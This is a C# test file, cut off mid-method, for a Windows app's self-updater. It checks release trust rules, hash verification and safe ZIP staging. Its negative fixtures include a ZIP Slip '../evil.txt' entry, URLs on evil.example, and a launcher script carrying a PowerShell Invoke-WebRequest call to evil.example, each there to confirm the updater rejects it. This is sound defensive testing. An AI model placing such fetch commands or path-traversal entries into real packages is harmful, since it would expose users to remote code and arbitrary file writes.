using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.IO;
using System.IO.Compression;
using System.Reflection;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using System.Web.Script.Serialization;
using System.Windows.Forms;
using CunTrack;
using Microsoft.Win32;

class UpdateChecks {
    static int pass, fail;
    static string tempRoot;
    static string realRunBefore;
    static string testKeyPath;
    const BindingFlags Private=BindingFlags.Instance|BindingFlags.NonPublic;
    static void Check(bool ok,string label){
        if(ok)pass++;else fail++;
        Console.WriteLine((ok?"PASS ":"FAIL ")+label);
    }
    static void Section(string name){Console.WriteLine("--- "+name+" ---");}
    static FieldInfo Field(string name){return typeof(AppForm).GetField(name,Private);}
    static object Call(AppForm f,string name,params object[] args){return typeof(AppForm).GetMethod(name,Private).Invoke(f,args);}
    static Control Find(Control root,string name){
        var c=root.Controls.Find(name,true);
        if(c.Length!=1)throw new Exception("Missing control "+name);
        return c[0];
    }
    static void Click(Control root,string name){((Button)Find(root,name)).PerformClick();Application.DoEvents();}
    static void Pump(int ms){var sw=Stopwatch.StartNew();do{Application.DoEvents();Thread.Sleep(12);}while(sw.ElapsedMilliseconds<ms);}
    static bool WaitFor(Func<bool> cond,int timeoutMs){var sw=Stopwatch.StartNew();while(sw.ElapsedMilliseconds<timeoutMs){Application.DoEvents();if(cond())return true;Thread.Sleep(15);}Application.DoEvents();return cond();}
    static string Sha256(string text){using(var sha=System.Security.Cryptography.SHA256.Create()){byte[] h=sha.ComputeHash(Encoding.UTF8.GetBytes(text));var sb=new StringBuilder();foreach(byte b in h)sb.Append(b.ToString("x2"));return sb.ToString();}}
    static string RealRunValue(){
        try{using(var k=Registry.CurrentUser.OpenSubKey(AppInfo.RunKeyPath,false)){if(k==null)return null;return k.GetValue(AppInfo.RunValueName) as string;}}catch{return null;}
    }
    static void CleanupTestKey(){
        try{Registry.CurrentUser.DeleteSubKeyTree(testKeyPath,false);}catch{}
    }
    static string MakePackage(string name,string version,string exeSource,bool includeReadme,Action<ZipArchive> extra){
        string dir=Path.Combine(tempRoot,name);
        Directory.CreateDirectory(dir);
        string exe=Path.Combine(dir,"AB-Track-"+version+".exe");
        File.Copy(exeSource,exe,true);
        File.WriteAllText(Path.Combine(dir,"Mulai-AB-Track.cmd"),"@echo off\r\nsetlocal\r\ncd /d \"%~dp0\"\r\nstart \"\" \"%~dp0AB-Track-"+version+".exe\"\r\nexit /b %errorlevel%\r\n",Encoding.ASCII);
        File.WriteAllText(Path.Combine(dir,"Baca-Dulu.txt"),"AB Track "+version+"\r\nPanduan singkat.\r\n",Encoding.UTF8);
        if(includeReadme)File.WriteAllText(Path.Combine(dir,"README.md"),"AB Track "+version+"\r\n",Encoding.UTF8);
        string zipPath=Path.Combine(tempRoot,name+".zip");
        if(File.Exists(zipPath))File.Delete(zipPath);
        using(var fs=new FileStream(zipPath,FileMode.CreateNew,FileAccess.Write,FileShare.None))
        using(var zip=new ZipArchive(fs,ZipArchiveMode.Create)){
            foreach(string file in Directory.GetFiles(dir)){
                var e=zip.CreateEntry(Path.GetFileName(file),CompressionLevel.Optimal);
                using(var input=File.OpenRead(file))
                using(var output=e.Open())input.CopyTo(output);
            }
            if(extra!=null)extra(zip);
        }
        return zipPath;
    }
    static void AddEntry(ZipArchive zip,string name,byte[] data){
        var e=zip.CreateEntry(name,CompressionLevel.Optimal);
        using(var s=e.Open())s.Write(data,0,data.Length);
    }
    static string WriteZip(string name,Action<ZipArchive> build){
        string path=Path.Combine(tempRoot,name);
        if(File.Exists(path))File.Delete(path);
        using(var fs=new FileStream(path,FileMode.CreateNew,FileAccess.Write,FileShare.None))
        using(var zip=new ZipArchive(fs,ZipArchiveMode.Create)){build(zip);}
        return path;
    }
    static Dictionary<string,object> Rel(string tag,bool draft,bool pre,string html,object[] assets){
        return new Dictionary<string,object>{{"tag_name",tag},{"name","AB Track "+tag},{"draft",draft},{"prerelease",pre},{"html_url",html},{"body","Catatan rilis uji."},{"assets",assets}};
    }
    static Dictionary<string,object> Asset(string name,string url,string digest,long size){
        return new Dictionary<string,object>{{"name",name},{"browser_download_url",url},{"digest",digest},{"size",size},{"state","uploaded"},{"content_type","application/zip"}};
    }
    static string OfficialHtml(string ver){return AppInfo.ReleaseTagPrefix+"v"+ver;}
    static string OfficialUrl(string ver,string asset){return AppInfo.DownloadPrefix+"v"+ver+"/"+asset;}
    static string FakeDigest(char c){return "sha256:"+new string(c,64);}
    static string Json(object o){return new JavaScriptSerializer().Serialize(o);}
    static string ValidReleaseJson(string ver,string assetName,string sha,long size){
        string url=OfficialUrl(ver,assetName);
        var rel=Rel("v"+ver,false,false,OfficialHtml(ver),new object[]{Asset(assetName,url,"sha256:"+sha,size)});
        return Json(new object[]{rel});
    }

    sealed class FixtureTransport : IUpdateTransport {
        public string JsonText="[]";
        public byte[] Payload;
        public bool Offline,Slow;
        public int Gets,Downloads;
        public string LastUrl="";
        public Task<string> GetStringAsync(string url,int maxBytes,CancellationToken ct){
            Gets++;
            if(Offline)throw new UpdateException("Tidak dapat terhubung ke GitHub saat memeriksa pembaruan. Periksa internet lalu coba lagi.");
            return Task.Run(async delegate {
                await Task.Delay(15,ct);
                return JsonText;
            },ct);
        }
        public Task DownloadAsync(string url,string destination,long maxBytes,Action<long,long> progress,CancellationToken ct){
            Downloads++;LastUrl=url;
            if(Offline)throw new UpdateException("Tidak dapat terhubung ke GitHub saat mengunduh pembaruan. Periksa internet lalu coba lagi.");
            return Task.Run(async delegate {
                using(var fs=new FileStream(destination,FileMode.CreateNew,FileAccess.Write,FileShare.None)){
                    if(Slow){
                        byte[] first=new byte[Math.Min(64,Payload.Length)];
                        Array.Copy(Payload,first,first.Length);
                        fs.Write(first,0,first.Length);fs.Flush();
                        if(progress!=null)progress(first.Length,Payload.Length);
                        while(true)await Task.Delay(40,ct);
                    } else {
                        await Task.Delay(15,ct);
                        fs.Write(Payload,0,Payload.Length);fs.Flush();
                        if(progress!=null)progress(Payload.Length,Payload.Length);
                    }
                }
            },ct);
        }
    }

    static void TestSettingsAndStartup(){
        Section("Settings dan AutoStart");
        AppSettings.OverridePath=Path.Combine(tempRoot,"settings.json");
        var missing=AppSettings.Load();
        Check(!missing.AutoUpdate&&missing.KeepSubjectSize,"Default setelan: auto-update mati, pertahankan ukuran aktif");
        missing.AutoUpdate=true;missing.KeepSubjectSize=false;
        string err;Check(missing.TrySave(out err),"Setelan tersimpan");
        var loaded=AppSettings.Load();
        Check(loaded.AutoUpdate&&!loaded.KeepSubjectSize,"Setelan dibaca ulang persis");
        File.WriteAllText(AppSettings.OverridePath,"{rusak",Encoding.UTF8);
        var broken=AppSettings.Load();
        Check(!broken.AutoUpdate&&broken.KeepSubjectSize,"Setelan rusak jatuh ke bawaan tanpa crash");
        string dirAsFile=Path.Combine(tempRoot,"settings-dir");
        Directory.CreateDirectory(dirAsFile);
        AppSettings.OverridePath=dirAsFile;
        var bad=new AppSettings();
        Check(!bad.TrySave(out err)&&!String.IsNullOrEmpty(err),"Path setelan tidak bisa ditulis ditolak dengan pesan");
        AppSettings.OverridePath=Path.Combine(tempRoot,"settings.json");

        var start=new AutoStart(testKeyPath,null);
        CleanupTestKey();
        Check(!start.IsEnabled(),"Auto-start awal nonaktif");
        string exe=@"C:\Program Files\AB Track\AB-Track-0.8.5.exe";
        Check(start.TryEnable(exe,out err)&&start.IsEnabled(),"Auto-start aktif per pengguna");
        Check(start.CurrentCommand()=="\""+exe+"\" --autostart","Perintah auto-start mengutip path dan memakai --autostart");
        Check(realRunBefore==RealRunValue(),"Registry Run asli tidak berubah saat auto-start uji");
        Check(start.TryDisable(out err)&&!start.IsEnabled(),"Auto-start bisa dimatikan");
        Check(start.TryDisable(out err),"Matikan auto-start berulang aman");
        Check(start.TryEnable("",out err)==false&&!String.IsNullOrEmpty(err),"Path kosong ditolak");
        var prod=new AutoStart();
        Check(prod.KeyPath==AppInfo.RunKeyPath&&AppInfo.RunKeyPath.StartsWith("Software\\Microsoft\\Windows\\CurrentVersion\\Run"),"Auto-start produksi memakai HKCU Run tanpa admin");
        CleanupTestKey();
    }

    static void TestReleaseParsing(){
        Section("Parsing rilis resmi dan verifikasi kepercayaan");
        var cur=new Version(0,8,5);
        string asset="AB-Track-0.9.0-Windows.zip",url=OfficialUrl("0.9.0",asset),sha=new string('a',64);
        var ok=UpdateService.ParseReleases(ValidReleaseJson("0.9.0",asset,sha,12345),cur);
        Check(ok.Available&&ok.Release.VersionText=="0.9.0"&&ok.Release.Sha256==sha&&ok.Release.Size==12345&&ok.Release.AssetName==asset,"Rilis stabil lebih baru diterima dengan SHA-256");
        var same=UpdateService.ParseReleases(ValidReleaseJson("0.8.5","AB-Track-0.8.5-Windows.zip",sha,100),cur);
        Check(!same.Available&&same.LatestVersion==new Version(0,8,5),"Versi sama dianggap sudah terbaru");
        var older=UpdateService.ParseReleases(ValidReleaseJson("0.8.4","AB-Track-0.8.4-Windows.zip",sha,100),cur);
        Check(!older.Available,"Versi lebih lama tidak menawarkan downgrade");
        var stable=Rel("v0.9.0",false,false,OfficialHtml("0.9.0"),new object[]{Asset("AB-Track-0.9.0-Windows.zip",OfficialUrl("0.9.0","AB-Track-0.9.0-Windows.zip"),"sha256:"+sha,100)});
        var pre=Rel("v0.9.1",false,true,OfficialHtml("0.9.1"),new object[]{Asset("AB-Track-0.9.1-Windows.zip",OfficialUrl("0.9.1","AB-Track-0.9.1-Windows.zip"),"sha256:"+sha,100)});
        var draft=Rel("v0.9.2",true,false,OfficialHtml("0.9.2"),new object[]{Asset("AB-Track-0.9.2-Windows.zip",OfficialUrl("0.9.2","AB-Track-0.9.2-Windows.zip"),"sha256:"+sha,100)});
        var suffix=Rel("v0.9.3-rc1",false,false,OfficialHtml("0.9.3-rc1"),new object[]{Asset("AB-Track-0.9.3-Windows.zip",OfficialUrl("0.9.3","AB-Track-0.9.3-Windows.zip"),"sha256:"+sha,100)});
        var pick=UpdateService.ParseReleases(Json(new object[]{pre,draft,suffix,stable}),cur);
        Check(pick.Available&&pick.Release.VersionText=="0.9.0","Prerelease, draft, dan tag tidak stabil diabaikan; stabil tertinggi dipilih");
        Check(Throws(delegate{UpdateService.ParseReleases(Json(new object[]{Rel("v0.9.0",false,false,OfficialHtml("0.9.0"),new object[]{Asset("AB-Track-0.9.0-Windows.zip",url,"",100)})}),cur);}),"Aset tanpa digest ditolak");
        Check(Throws(delegate{UpdateService.ParseReleases(Json(new object[]{Rel("v0.9.0",false,false,OfficialHtml("0.9.0"),new object[]{Asset("AB-Track-0.9.0-Windows.zip",url,"sha256:abc",100)})}),cur);}),"Digest SHA-256 tidak valid ditolak");
        Check(Throws(delegate{UpdateService.ParseReleases(Json(new object[]{Rel("v0.9.0",false,false,OfficialHtml("0.9.0"),new object[]{Asset("AB-Track-0.9.0-Windows.zip","https://evil.example/AB-Track-0.9.0-Windows.zip","sha256:"+sha,100)})}),cur);}),"URL aset di luar GitHub resmi ditolak");
        Check(Throws(delegate{UpdateService.ParseReleases(Json(new object[]{Rel("v0.9.0",false,false,OfficialHtml("0.9.0"),new object[]{Asset("AB-Track-0.9.0-Windows.zip","https://github.com/other/repo/releases/download/v0.9.0/AB-Track-0.9.0-Windows.zip","sha256:"+sha,100)})}),cur);}),"URL aset repo lain ditolak");
        Check(Throws(delegate{UpdateService.ParseReleases(Json(new object[]{Rel("v0.9.0",false,false,"https://evil.example/release",new object[]{Asset("AB-Track-0.9.0-Windows.zip",url,"sha256:"+sha,100)})}),cur);}),"Tautan rilis bukan repo resmi ditolak");
        Check(Throws(delegate{UpdateService.ParseReleases(Json(new object[]{Rel("v0.9.0",false,false,OfficialHtml("0.9.0"),new object[]{Asset("AB-Track-0.8.9-Windows.zip",OfficialUrl("0.9.0","AB-Track-0.8.9-Windows.zip"),"sha256:"+sha,100)})}),cur);}),"Nama aset tidak sesuai versi rilis ditolak");
        Check(Throws(delegate{UpdateService.ParseReleases(Json(new object[]{Rel("v0.9.0",false,false,OfficialHtml("0.9.0"),new object[]{Asset("AB-Track-0.9.0-WL-Windows.zip",OfficialUrl("0.9.0","AB-Track-0.9.0-WL-Windows.zip"),"sha256:"+sha,100),Asset("AB-Track-0.9.0-Foo-Windows.zip",OfficialUrl("0.9.0","AB-Track-0.9.0-Foo-Windows.zip"),"sha256:"+sha,100)})}),cur);}),"Dua aset kandidat ambigu ditolak");
        var preferred=UpdateService.ParseReleases(Json(new object[]{Rel("v0.9.0",false,false,OfficialHtml("0.9.0"),new object[]{Asset("AB-Track-0.9.0-WL-Windows.zip",OfficialUrl("0.9.0","AB-Track-0.9.0-WL-Windows.zip"),"sha256:"+sha,100),Asset("AB-Track-0.9.0-Windows.zip",url,"sha256:"+sha,100)})}),cur);
        Check(preferred.Available&&preferred.Release.AssetName=="AB-Track-0.9.0-Windows.zip","Aset nama persis dipilih saat ada varian lain");
        Check(Throws(delegate{UpdateService.ParseReleases(Json(new object[]{Rel("v0.9.0",false,false,OfficialHtml("0.9.0"),new object[]{Asset("AB-Track-0.9.0-Windows.zip",url,"sha256:"+sha,0)})}),cur);}),"Ukuran aset nol ditolak");
        Check(Throws(delegate{UpdateService.ParseReleases("bukan json",cur);}),"JSON rusak ditolak");
        Check(Throws(delegate{UpdateService.ParseReleases("{}",cur);}),"JSON bukan array ditolak");
        Check(Throws(delegate{UpdateService.ParseReleases("[]",cur);}),"Daftar rilis kosong ditolak");
    }
    static bool Throws(Action a){try{a();return false;}catch(UpdateException){return true;}catch{return false;}}

    static void TestDownloadAndZip(string builtExe){
        Section("Unduhan, SHA-256, cancel, offline, dan keamanan ZIP");
        string ver=AppInfo.Version;
        string pkgZip=MakePackage("pkg-"+ver,ver,builtExe,false,null);
        byte[] payload=File.ReadAllBytes(pkgZip);
        string sha=PackageValidator.Sha256File(pkgZip);
        var transport=new FixtureTransport{Payload=payload,JsonText=ValidReleaseJson(ver,"AB-Track-"+ver+"-Windows.zip",sha,payload.Length)};
        string work=Path.Combine(tempRoot,"work");
        string install=Path.Combine(tempRoot,"install-sim");
        Directory.CreateDirectory(install);
        var svc=new UpdateService("0.8.4",transport,work,install);
        var check=svc.CheckAsync(CancellationToken.None).GetAwaiter().GetResult();
        Check(check.Available&&check.Release.VersionText==ver,"CheckAsync memilih pembaruan "+ver+" dari 0.8.4");
        string zip=svc.DownloadAsync(check.Release,null,CancellationToken.None).GetAwaiter().GetResult();
        Check(File.Exists(zip)&&PackageValidator.Sha256File(zip)==sha,"Unduhan resmi diverifikasi SHA-256");
        var staged=svc.Stage(zip,check.Release,CancellationToken.None);
        Check(File.Exists(Path.Combine(staged.StagingDir,"AB-Track-"+ver+".exe"))&&File.Exists(Path.Combine(staged.StagingDir,"Mulai-AB-Track.cmd"))&&File.Exists(Path.Combine(staged.StagingDir,"Baca-Dulu.txt")),"ZIP valid diekstrak ke staging");
        Check(Directory.GetFiles(staged.StagingDir).Length==3,"Staging hanya berisi berkas paket resmi");

        var badHash=new FixtureTransport{Payload=payload,JsonText=ValidReleaseJson(ver,"AB-Track-"+ver+"-Windows.zip",new string('b',64),payload.Length)};
        var svcBad=new UpdateService("0.8.4",badHash,Path.Combine(tempRoot,"work-badhash"),install);
        var relBad=svcBad.CheckAsync(CancellationToken.None).GetAwaiter().GetResult().Release;
        Check(ThrowsDownload(svcBad,relBad,"SHA-256"),"SHA-256 tidak cocok menolak pembaruan");
        Check(!Directory.Exists(Path.Combine(tempRoot,"work-badhash"))||Directory.GetFiles(Path.Combine(tempRoot,"work-badhash"),"*.zip*").Length==0,"Berkas gagal verifikasi dihapus");

        var badSize=new FixtureTransport{Payload=payload,JsonText=ValidReleaseJson(ver,"AB-Track-"+ver+"-Windows.zip",sha,payload.Length+7)};
        var svcSize=new UpdateService("0.8.4",badSize,Path.Combine(tempRoot,"work-badsize"),install);
        var relSize=svcSize.CheckAsync(CancellationToken.None).GetAwaiter().GetResult().Release;
        Check(ThrowsDownload(svcSize,relSize,"Ukuran"),"Ukuran tidak sesuai menolak pembaruan");
        Check(Directory.GetFiles(Path.Combine(tempRoot,"work-badsize"),"*.part").Length==0,"Berkas .part dihapus setelah ukuran gagal");

        var offline=new FixtureTransport{Offline=true};
        var svcOff=new UpdateService("0.8.4",offline,Path.Combine(tempRoot,"work-offline"),install);
        Check(Throws(delegate{svcOff.CheckAsync(CancellationToken.None).GetAwaiter().GetResult();}),"Offline saat cek menghasilkan error yang ditangani");
        var slow=new FixtureTransport{Payload=payload,Slow=true,JsonText=ValidReleaseJson(ver,"AB-Track-"+ver+"-Windows.zip",sha,payload.Length)};
        string workCancel=Path.Combine(tempRoot,"work-cancel");
        var svcCancel=new UpdateService("0.8.4",slow,workCancel,install);
        var relCancel=svcCancel.CheckAsync(CancellationToken.None).GetAwaiter().GetResult().Release;
        using(var cts=new CancellationTokenSource()){
            var task=svcCancel.DownloadAsync(relCancel,delegate(long a,long b){cts.Cancel();},cts.Token);
            bool canceled=false;try{task.GetAwaiter().GetResult();}catch(OperationCanceledException){canceled=true;}catch(AggregateException ae){canceled=ae.InnerException is OperationCanceledException;}
            Check(canceled,"Cancel unduhan menghentikan transfer");
        }
        Check(!Directory.Exists(workCancel)||Directory.GetFiles(workCancel,"*.part").Length==0,"Cancel unduhan membersihkan berkas parsial");

        string badRoot=Path.Combine(tempRoot,"zip-negative");
        Directory.CreateDirectory(badRoot);
        var rel=new UpdateRelease{Version=AppInfo.ParseLooseVersion(ver),VersionText=ver,Tag="v"+ver,Name="AB Track "+ver,AssetName="AB-Track-"+ver+"-Windows.zip",AssetUrl=OfficialUrl(ver,"AB-Track-"+ver+"-Windows.zip"),Sha256=sha,Size=payload.Length};
        string slip=WriteZip(Path.Combine(badRoot,"slip.zip"),delegate(ZipArchive z){
            AddEntry(z,"AB-Track-"+ver+".exe",File.ReadAllBytes(builtExe));
            AddEntry(z,"Mulai-AB-Track.cmd",Encoding.ASCII.GetBytes("start AB-Track-"+ver+".exe"));
            AddEntry(z,"Baca-Dulu.txt",Encoding.UTF8.GetBytes("AB Track"));
            AddEntry(z,"../evil.txt",Encoding.UTF8.GetBytes("bad"));
        });
        string stageRoot=Path.Combine(tempRoot,"work-zip");
        var svcZip=new UpdateService("0.8.4",new FixtureTransport(),stageRoot,install);
        Check(ThrowsStage(svcZip,slip,rel),"ZIP Slip ../ ditolak");
        Check(!File.Exists(Path.Combine(tempRoot,"evil.txt")),"ZIP Slip tidak menulis di luar staging");
        string extra=WriteZip(Path.Combine(badRoot,"extra.zip"),delegate(ZipArchive z){
            AddEntry(z,"AB-Track-"+ver+".exe",File.ReadAllBytes(builtExe));
            AddEntry(z,"Mulai-AB-Track.cmd",Encoding.ASCII.GetBytes("start AB-Track-"+ver+".exe"));
            AddEntry(z,"Baca-Dulu.txt",Encoding.UTF8.GetBytes("AB Track"));
            AddEntry(z,"payload.dll",new byte[]{1,2,3});
        });
        Check(ThrowsStage(svcZip,extra,rel),"Berkas tambahan di ZIP ditolak");
        string missing=WriteZip(Path.Combine(badRoot,"missing.zip"),delegate(ZipArchive z){
            AddEntry(z,"AB-Track-"+ver+".exe",File.ReadAllBytes(builtExe));
            AddEntry(z,"Mulai-AB-Track.cmd",Encoding.ASCII.GetBytes("start AB-Track-"+ver+".exe"));
        });
        Check(ThrowsStage(svcZip,missing,rel),"ZIP tidak lengkap ditolak");
        string badCmd=WriteZip(Path.Combine(badRoot,"badcmd.zip"),delegate(ZipArchive z){
            AddEntry(z,"AB-Track-"+ver+".exe",File.ReadAllBytes(builtExe));
            AddEntry(z,"Mulai-AB-Track.cmd",Encoding.ASCII.GetBytes("@echo off\r\npowershell -Command Invoke-WebRequest https://evil.example/x\r\nAB-Track-"+ver+".exe\r\n"));
            AddEntry(z,"Baca-Dulu.txt",Encoding.UTF8.GetBytes("AB Track"));
        });
        Check(ThrowsStage(svcZip,badCmd,rel),"Perintah jaringan di Mulai-AB-Track.cmd ditolak");
        string folder=WriteZip(Path.Combine(badRoot,"folder.zip"),delegate(ZipArchive z){
            AddEntry(z,"AB-Track-"+ver+".exe",File.ReadAllBytes(builtExe));
            AddEntry(z,"Mulai-AB-Track.cmd",Encoding.ASCII.GetBytes("start AB-Track-"+ver+".exe"));
            AddEntry(z,"Baca-Dulu.txt",Encoding.UTF8.GetBytes("AB Track"));
            z.CreateEntry("docs/");
        });
        Check(ThrowsStage(svcZip,folder,rel),"Folder di ZIP ditolak");
        string many=WriteZip(Path.Combine(badRoot,"many.zip"),delegate(ZipArchive z){
            AddEntry(z,"AB-Track-"+ver+".exe",File.ReadAllBytes(builtExe));
            AddEntry(z,"Mulai-AB-Track.cmd",Encoding.ASCII.GetBytes("start AB-Track-"+ver+".exe"));
            AddEntry(z,"Baca-Dulu.txt",Encoding.UTF8.GetBytes("AB Track"));
            for(int i=0;i<20;i++)AddEntry(z,"x"+i+".txt",new byte[]{1});
        });
        Check(ThrowsStage(svcZip,many,rel),"ZIP dengan terlalu banyak entri ditolak");
        string symlink=WriteZip(Path.Combine(badRoot,"symlink.zip"),delegate(ZipArchive z){
            AddEntry(z,"AB-Track-"+ver+".exe",File.ReadAllBytes(builtExe));
            AddEntry(z,"Mulai-AB-Track.cmd",Encoding.ASCII.GetBytes("start AB-Track-"+ver+".exe"));
            AddEntry(z,"Baca-Dulu.txt",Encoding.UTF8.GetBytes("AB Track"));
            var e=z.CreateEntry("README.md");e.ExternalAttributes=unchecked((int)0xA1FF0000);
            using(var s=e.Open())s.WriteByte(1);
        });
        Check(ThrowsStage(svcZip,symlink,rel),"Tautan simbolik di ZIP ditolak");
        string wrongExe=WriteZip(Path.Combine(badRoot,"wrongver.zip"),delegate(ZipArchive z){
            AddEntry(z,"AB-Track-0.8.6.exe",File.ReadAllBytes(builtExe));
            AddEntry(z,"Mulai-AB-Track.cmd",Encoding.ASCII.GetBytes("start AB-Track-0.8.6.exe"));
            AddEntry(z,"Baca-Dulu.txt",Encoding.UTF8.GetBytes("AB Track"));
        });
        var rel86=new UpdateRelease{Version=new Version(0,8,6),VersionText="0.8.6",Tag="v0.8.6",Name="AB Track 0.8.6",AssetName="AB-Track-0.8.6-Windows.zip",AssetUrl=OfficialUrl("0.8.6","AB-Track-0.8.6-Windows.zip"),Sha256=sha,Size=payload.Length};
        Check(ThrowsStage(svcZip,wrongExe,rel86),"EXE dengan versi berbeda dari rilis ditolak");
        string corrupt=Path.Combine(badRoot,"corrupt.zip");File.WriteAllBytes(corrupt,new byte[]{1,2,3,4,5});
        Check(ThrowsStage(svcZip,corrupt,rel),"ZIP rusak ditolak");
        Check(Directory.GetDirectories(stageRoot,"stage-*").Length==0,"Staging gagal selalu dibersihkan");
    }
    static bool ThrowsDownload(UpdateService svc,UpdateRelease rel,string contains){
        try{svc.DownloadAsync(rel,null,CancellationToken.None).GetAwaiter().GetResult();return false;}
        catch(UpdateException ex){return ex.Message.IndexOf(contains,StringComparison.OrdinalIgnoreCase)>=0;}
        catch(AggregateException ae){var ex=ae.InnerException as UpdateException;return ex!=null&&ex.Message.IndexOf(contains,StringComparison.OrdinalIgnoreCase)>=0;}
    }
    static bool ThrowsStage(UpdateService svc,string zip,UpdateRelease rel){
        try{svc.Stage(zip,rel,CancellationToken.None);return false;}catch(UpdateException){return true;}catch(AggregateException ae){return ae.InnerException is UpdateException;}
    }

    static int RunHelper(string helperExe,string staging,string target,string backup,string version,string log,bool noRestart,string extra){
        var psi=new ProcessStartInfo{FileName=helperExe,UseShellExecute=false,CreateNoWindow=true};
        psi.Arguments="--apply-update --staging \""+staging+"\" --target \""+target+"\" --backup \""+backup+"\" --version \""+version+"\" --pid 0 --log \""+log+"\" --quiet"+(noRestart?" --no-restart":"")+(extra??"");
        using(var p=Process.Start(psi)){if(!p.WaitForExit(30000)){try{p.Kill();}catch{}return -99;}return p.ExitCode;}
    }
    static void TestInstaller(string builtExe){
        Section("Pemasang: ganti instalasi dan rollback");
        string ver=AppInfo.Version;
        string pkgZip=MakePackage("pkg-install",ver,builtExe,false,null);
        byte[] payload=File.ReadAllBytes(pkgZip);string sha=PackageValidator.Sha256File(pkgZip);
        var tr=new FixtureTransport{Payload=payload,JsonText=ValidReleaseJson(ver,"AB-Track-"+ver+"-Windows.zip",sha,payload.Length)};
        string work=Path.Combine(tempRoot,"work-install");
        var svc=new UpdateService("0.8.3",tr,work,Path.Combine(tempRoot,"installer-target"));
        var rel=svc.CheckAsync(CancellationToken.None).GetAwaiter().GetResult().Release;
        string zip=svc.DownloadAsync(rel,null,CancellationToken.None).GetAwaiter().GetResult();
        var staged=svc.Stage(zip,rel,CancellationToken.None);

        string target=Path.Combine(tempRoot,"installer-target");Directory.CreateDirectory(target);
        File.WriteAllBytes(Path.Combine(target,"AB-Track-0.8.3.exe"),new byte[]{9,9,9});
        File.WriteAllText(Path.Combine(target,"Mulai-AB-Track.cmd"),"old cmd");
        File.WriteAllText(Path.Combine(target,"Baca-Dulu.txt"),"old readme");
        File.WriteAllText(Path.Combine(target,"notes.txt"),"keep me");
        string backup=Path.Combine(tempRoot,"installer-backup"),log=Path.Combine(tempRoot,"installer.log");
        CleanupTestKey();var oldAuto=new AutoStart(testKeyPath,null);string errAuto;oldAuto.TryEnable(@"C:\Old\AB-Track-0.8.3.exe",out errAuto);
        int code=RunHelper(builtExe,staged.StagingDir,target,backup,ver,log,true," --run-key \""+testKeyPath+"\" --run-value \"AB-Track\"");
        Check(code==0,"Helper pemasang berhasil mengganti instalasi");
        Check(File.Exists(Path.Combine(target,"AB-Track-"+ver+".exe"))&&PackageValidator.Sha256File(Path.Combine(target,"AB-Track-"+ver+".exe"))==PackageValidator.Sha256File(builtExe),"EXE baru terpasang dengan isi benar");
        Check(!File.Exists(Path.Combine(target,"AB-Track-0.8.3.exe")),"EXE versi lama dihapus setelah sukses");
        Check(File.ReadAllText(Path.Combine(target,"Mulai-AB-Track.cmd")).Contains("AB-Track-"+ver+".exe")&&File.ReadAllText(Path.Combine(target,"Baca-Dulu.txt")).Contains(ver),"Berkas pendamping diperbarui");
        Check(File.ReadAllText(Path.Combine(target,"notes.txt"))=="keep me","Berkas pengguna di folder instalasi tidak dihapus");
        Check(!Directory.Exists(backup),"Backup dibersihkan setelah sukses");
        Check(File.Exists(log)&&File.ReadAllText(log).Contains("SELESAI"),"Log pemasangan sukses ditulis");
        Check(new AutoStart(testKeyPath,null).CurrentCommand()=="\""+Path.Combine(target,"AB-Track-"+ver+".exe")+"\" --autostart","Auto-start ikut diperbarui ke versi baru setelah sukses");

        string target2=Path.Combine(tempRoot,"installer-target2");Directory.CreateDirectory(target2);
        File.WriteAllBytes(Path.Combine(target2,"AB-Track-0.8.3.exe"),new byte[]{7,7,7});
        File.WriteAllText(Path.Combine(target2,"Mulai-AB-Track.cmd"),"old cmd 2");
        File.WriteAllText(Path.Combine(target2,"Baca-Dulu.txt"),"old readme 2");
        string lockPath=Path.Combine(target2,"Mulai-AB-Track.cmd");
        string backup2=Path.Combine(tempRoot,"installer-backup2"),log2=Path.Combine(tempRoot,"installer2.log");
        CleanupTestKey();new AutoStart(testKeyPath,null).TryEnable(@"C:\Old\AB-Track-0.8.3.exe",out errAuto);
        int code2;
        using(var hold=new FileStream(lockPath,FileMode.Open,FileAccess.ReadWrite,FileShare.Read)){
            code2=RunHelper(builtExe,staged.StagingDir,target2,backup2,ver,log2,true," --run-key \""+testKeyPath+"\" --run-value \"AB-Track\"");
        }
        Check(code2!=0,"Helper gagal saat berkas tujuan terkunci");
        Check(!File.Exists(Path.Combine(target2,"AB-Track-"+ver+".exe")),"Berkas baru hasil gagal di-rollback");
        Check(File.ReadAllBytes(Path.Combine(target2,"AB-Track-0.8.3.exe")).Length==3&&File.ReadAllText(Path.Combine(target2,"Baca-Dulu.txt"))=="old readme 2"&&File.ReadAllText(Path.Combine(target2,"Mulai-AB-Track.cmd"))=="old cmd 2","Instalasi lama utuh setelah rollback");
        Check(File.Exists(log2)&&File.ReadAllText(log2).Contains("ROLLBACK"),"Log rollback ditulis");
        Check(new AutoStart(testKeyPath,null).CurrentCommand().Contains("AB-Track-0.8.3.exe"),"Auto-start tidak diubah saat rollback");

        string target3=Path.Combine(tempRoot,"installer-target3");Directory.CreateDirectory(target3);
        File.WriteAllBytes(Path.Combine(target3,"AB-Track-0.8.3.exe"),new byte[]{5,5,5});
        string badStaging=Path.Combine(tempRoot,"bad-staging");Directory.CreateDirectory(badStaging);
        File.WriteAllBytes(Path.Combine(badStaging,"AB-Track-"+ver+".exe"),File.ReadAllBytes(builtExe));
        File.WriteAllText(Path.Combine(badStaging,"Mulai-AB-Track.cmd"),"start AB-Track-"+ver+".exe");
        File.WriteAllText(Path.Combine(badStaging,"Baca-Dulu.txt"),"AB Track");
        File.WriteAllText(Path.Combine(badStaging,"evil.dll"),"x");
        int code3=RunHelper(builtExe,badStaging,target3,Path.Combine(tempRoot,"b3"),ver,Path.Combine(tempRoot,"l3.log"),true,"");
        Check(code3!=0&&File.Exists(Path.Combine(target3,"AB-Track-0.8.3.exe"))&&!File.Exists(Path.Combine(target3,"AB-Track-"+ver+".exe")),"Helper menolak staging tidak aman tanpa menyentuh instalasi");
    }

    static void TestHttpTransport(string builtExe){
        Section("Transport HTTP nyata (loopback fixture)");
        string body="{\"ok\":true}";
        using(var server=new MiniHttpServer(body,null)){
            var tr=new HttpUpdateTransport{EnforceOfficialHosts=false};
            string got=tr.GetStringAsync("http://127.0.0.1:"+server.Port+"/releases",1024,CancellationToken.None).GetAwaiter().GetResult();
            Check(got==body,"HttpUpdateTransport membaca respons JSON");
            var strict=new HttpUpdateTransport();
            bool strictReject=false;
